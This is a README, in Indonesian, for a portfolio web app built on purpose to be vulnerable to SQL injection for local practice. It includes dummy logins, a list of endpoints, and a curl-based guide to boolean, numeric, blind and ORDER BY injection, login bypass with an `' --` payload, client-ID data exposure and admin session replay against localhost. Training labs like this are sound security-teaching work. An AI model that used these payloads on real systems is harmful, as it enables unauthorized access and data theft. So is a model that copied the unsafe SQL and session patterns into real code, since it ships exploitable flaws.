# Vierda Portfolio

Website portfolio dinamis dengan client portal, portfolio search, inquiry status, testimonial filter, invoice view, dan admin report dummy. Aplikasi ini sengaja dibuat rentan SQL injection untuk latihan lokal.

> Penting: project ini hanya untuk local testing. Jangan deploy ke internet karena beberapa endpoint memang sengaja memakai raw SQL dan session token dummy disimpan plaintext di database.

## Stack

- React + Vite
- Express
- SQLite in-memory via `sql.js`
- Docker Compose
- Port: `8834`

## Menjalankan Aplikasi

Install dependency:

```bash
npm install
```

Build frontend:

```bash
npm run build
```

Run tanpa Docker:

```bash
npm start
```

Run dengan Docker:

```bash
docker compose up --build -d
```

Buka:

```text
http://localhost:8834
```

Halaman utama:

```text
http://localhost:8834/
```

Portfolio endpoint:

```text
http://localhost:8834/portfolio
```

Client portal endpoint:

```text
http://localhost:8834/client-portal
```

Stop Docker:

```bash
docker compose down
```

## Akun Dummy

Client:

```text
Email: daniel@budispeed.test
Password: client-blue-2026
```

Client lain di database:

```text
maya@northline.test / northline-view
raka@livora.test / livora-review
```

Admin dummy session replay:

```text
portfolio_session=adm_session_local_replay_8834
```

## Endpoint Utama

Health:

```text
GET /api/health
```

Portfolio:

```text
GET /api/projects?search=&category=&year=&sort=
GET /api/projects/:id
```

Testimonials:

```text
GET /api/testimonials?company=&role=
```

Inquiry:

```text
POST /api/inquiries
GET /api/inquiries/status?email=
```

Client:

```text
POST /api/client/login
POST /api/client/logout
GET /api/client/me
GET /api/client/projects?clientId=
GET /api/client/invoices?clientId=&status=&sort=
```

Admin:

```text
GET /api/admin/reports?range=&sort=
```

## Guide Testing Normal

1. Buka `http://localhost:8834`.
2. Klik navbar `Portfolio`; browser harus pindah ke `/portfolio`.
3. Coba search `app`, category `Mobile`, sort `Newest`.
4. Klik salah satu project card; modal detail harus muncul.
5. Klik navbar `Client Portal`; browser harus pindah ke `/client-portal`.
6. Login dengan `daniel@budispeed.test` dan `client-blue-2026`.
7. Pastikan daftar project dan invoice client tampil.
8. Buka homepage, submit contact form, lalu cek status inquiry memakai email yang sama.
9. Filter testimonials berdasarkan company, misalnya `Budi`.

Command smoke test:

```bash
curl http://localhost:8834/api/health
curl "http://localhost:8834/api/projects?search=app&sort=year%20DESC"
curl "http://localhost:8834/api/testimonials?company=Budi&role=Founder"
```

Login client via curl:

```bash
curl -i -c cookies.txt \
  -H "Content-Type: application/json" \
  -d "{\"email\":\"daniel@budispeed.test\",\"password\":\"client-blue-2026\"}" \
  http://localhost:8834/api/client/login

curl -b cookies.txt http://localhost:8834/api/client/me
curl -b cookies.txt http://localhost:8834/api/client/projects
curl -b cookies.txt http://localhost:8834/api/client/invoices
```

Admin session replay dummy:

```bash
curl -H "Cookie: portfolio_session=adm_session_local_replay_8834" \
  http://localhost:8834/api/admin/reports
```

## Guide Testing SQL Injection Lokal

Semua testing di bagian ini hanya untuk aplikasi lokal ini.

### 1. Error-Based Check pada ORDER BY

Endpoint:

```text
GET /api/projects?sort=
```

Input:

```text
not_a_column
```

Command:

```bash
curl "http://localhost:8834/api/projects?sort=not_a_column"
```

Expected: response error SQL seperti `no such column`.

### 2. Boolean Behavior pada Portfolio Search

Endpoint:

```text
GET /api/projects?search=
```

Contoh input yang mengubah hasil:

```text
' OR 1=1 --
```

Command:

```bash
curl "http://localhost:8834/api/projects?search='%20OR%201=1%20--"
```

Expected: hasil project menjadi lebih luas dari search normal.

### 3. Numeric Injection pada Project Detail

Endpoint:

```text
GET /api/projects/:id
```

Command normal:

```bash
curl http://localhost:8834/api/projects/1
```

Contoh ekspresi numeric:

```bash
curl "http://localhost:8834/api/projects/1%20OR%201=1"
```

Expected: query tetap dievaluasi sebagai SQL expression oleh backend.

### 4. Login Bypass Check

Endpoint:

```text
POST /api/client/login
```

Contoh body:

```json
{
  "email": "daniel@budispeed.test' --",
  "password": "wrong"
}
```

Command:

```bash
curl -i -c cookies.txt \
  -H "Content-Type: application/json" \
  -d "{\"email\":\"daniel@budispeed.test' --\",\"password\":\"wrong\"}" \
  http://localhost:8834/api/client/login
```

Expected: login dapat berhasil karena bagian password terkomentar di raw SQL.

### 5. Horizontal Data Exposure pada Client Projects

Login client dulu, lalu ubah `clientId`.

```bash
curl -b cookies.txt "http://localhost:8834/api/client/projects?clientId=1"
curl -b cookies.txt "http://localhost:8834/api/client/projects?clientId=2"
curl -b cookies.txt "http://localhost:8834/api/client/projects?clientId=1%20OR%201=1"
```

Expected: data project bisa melebar karena filter `clientId` tidak diparameterisasi.

### 6. Invoice ORDER BY Injection Check

```bash
curl -b cookies.txt "http://localhost:8834/api/client/invoices?clientId=1&sort=amount%20DESC"
curl -b cookies.txt "http://localhost:8834/api/client/invoices?clientId=1&sort=not_a_column"
```

Expected: sort valid mengubah urutan, sort invalid menghasilkan error SQL.

### 7. Blind-Style Inquiry Status

Endpoint:

```text
GET /api/inquiries/status?email=
```

Normal:

```bash
curl "http://localhost:8834/api/inquiries/status?email=nadia@example.test"
```

Boolean condition:

```bash
curl "http://localhost:8834/api/inquiries/status?email=nadia@example.test'%20AND%201=1%20--"
curl "http://localhost:8834/api/inquiries/status?email=nadia@example.test'%20AND%201=2%20--"
```

Expected: response `found` berbeda.

### 8. Session/JWT Takeover Behavior

Admin session token dummy disimpan di tabel `sessions` dan bisa dipakai ulang sebagai cookie:

```bash
curl -H "Cookie: portfolio_session=adm_session_local_replay_8834" \
  http://localhost:8834/api/client/me

curl -H "Cookie: portfolio_session=adm_session_local_replay_8834" \
  http://localhost:8834/api/admin/reports
```

Expected: request dikenali sebagai admin dummy dan admin report bisa dibuka.

## Catatan Implementasi

- Database dibuat ulang setiap server start, jadi data tambahan dari contact form akan reset saat container restart.
- File `server.js` berisi komentar `Intentionally unsafe` untuk endpoint yang memang dibuat rentan.
- Tidak ada email sungguhan, secret sungguhan, atau integrasi eksternal.
- Jangan gunakan pola SQL/auth di project production.
